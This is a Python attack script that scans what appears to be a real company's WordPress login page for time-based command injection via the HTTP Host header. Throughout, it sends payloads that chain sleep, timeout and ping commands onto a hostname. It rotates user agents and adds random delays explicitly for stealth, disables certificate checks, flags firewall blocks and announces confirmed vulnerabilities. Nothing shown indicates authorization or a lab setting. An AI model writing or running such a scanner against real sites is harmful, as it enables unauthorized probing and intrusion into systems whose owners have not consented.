import requests
import time
import statistics
import random
from urllib3.exceptions import InsecureRequestWarning

# Suppress SSL warnings for cleaner output
requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

# --- CONFIGURATION ---
TARGET_URL = "https://everphone.com/wp-login.php"
INJECTION_DELAY = 10  # Seconds we want the server to sleep
TIMEOUT_LIMIT = 20    # Max time to wait for a response

# Payloads (Mix of Linux & Windows commands)
PAYLOADS = [
    f"example.com; sleep {INJECTION_DELAY};",          # Linux basic
    f"example.com | sleep {INJECTION_DELAY}",           # Linux Pipe
    f"example.com || sleep {INJECTION_DELAY}",          # Linux OR
    f"example.com && sleep {INJECTION_DELAY}",          # Linux AND
    f"example.com; timeout /t {INJECTION_DELAY};",      # Windows
    f"example.com & ping -n {INJECTION_DELAY} 127.0.0.1" # Windows Ping trick
]

# Random User Agents for Stealth
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.107 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Mobile/15E148 Safari/604.1"
]

def get_random_headers(payload=None):
    headers = {
        'User-Agent': random.choice(USER_AGENTS),
        'Accept': '*/*',
        'Connection': 'keep-alive'
    }
    if payload:
        headers['Host'] = payload
    return headers

def measure_request(url, payload=None):
    headers = get_random_headers(payload)
    
    try:
        start_time = time.time()
        # verify=False for stealth/speed (ignores SSL errors)
        response = requests.get(url, headers=headers, verify=False, timeout=TIMEOUT_LIMIT)
        end_time = time.time()
        
        total_time = end_time - start_time
        return total_time, response.status_code, len(response.content)
    
    except requests.exceptions.ReadTimeout:
        return TIMEOUT_LIMIT, 408, 0 # Treated as success if it timed out due to sleep
    except Exception as e:
        return 0, 0, 0 # Connection Error

def run_test():
    print(f"\n[+] TARGET: {TARGET_URL}")
    print("[*] Initializing Autonomous Scanner...")
    
    # --- PHASE 1: BASELINE ---
    print("\n[1] Calculating Normal Baseline (Stealth Mode)...")
    baselines = []
    for i in range(5):
        t, status, size = measure_request(TARGET_URL)
        print(f"    - Probe {i+1}: {t:.2f}s (Status: {status})")
        baselines.append(t)
        time.sleep(random.uniform(0.5, 1.5)) # Jitter (Stealth delay)
    
    avg_baseline = statistics.mean(baselines)
    print(f"[*] Average Normal Response Time: {avg_baseline:.4f} seconds")
    
    # --- PHASE 2: INJECTION ATTACK ---
    print("\n[2] Launching Advanced Payload Injection...")
    
    for payload in PAYLOADS:
        print(f"\n---> Testing Payload: {payload}")
        
        # Attack Request
        t, status, size = measure_request(TARGET_URL, payload)
        
        print(f"     Response Time: {t:.4f}s | Status: {status}")
        
        # --- ANALYSIS ---
        # 1. Check for WAF Blocks
        if status in [403, 406]:
            print("     [!] WAF DETECTED: The firewall blocked this request immediately.")
            continue
            
        # 2. Check for Immediate Rejection (Connection close)
        if t < avg_baseline * 0.5:
             print("     [-] REJECTED: Server dropped connection faster than normal.")
             continue

        # 3. Check for Success (Time Delay)
        # If time is greater than Baseline + Injection Delay - Overhead
        if t > (avg_baseline + INJECTION_DELAY - 2):
            print("\n" + "="*50)
            print(f" [!!!] VULNERABILITY CONFIRMED [!!!]")
            print(f" Payload: {payload}")
            print(f" Expected Delay: {INJECTION_DELAY}s")
            print(f" Actual Delay: {t:.2f}s")
            print("="*50 + "\n")
            return # Stop if found
            
        else:
            print("     [-] FAILED: No time delay observed.")

    print("\n[*] Scan Complete. No time-based vulnerabilities found on Host header.")

if __name__ == "__main__":
    run_test()
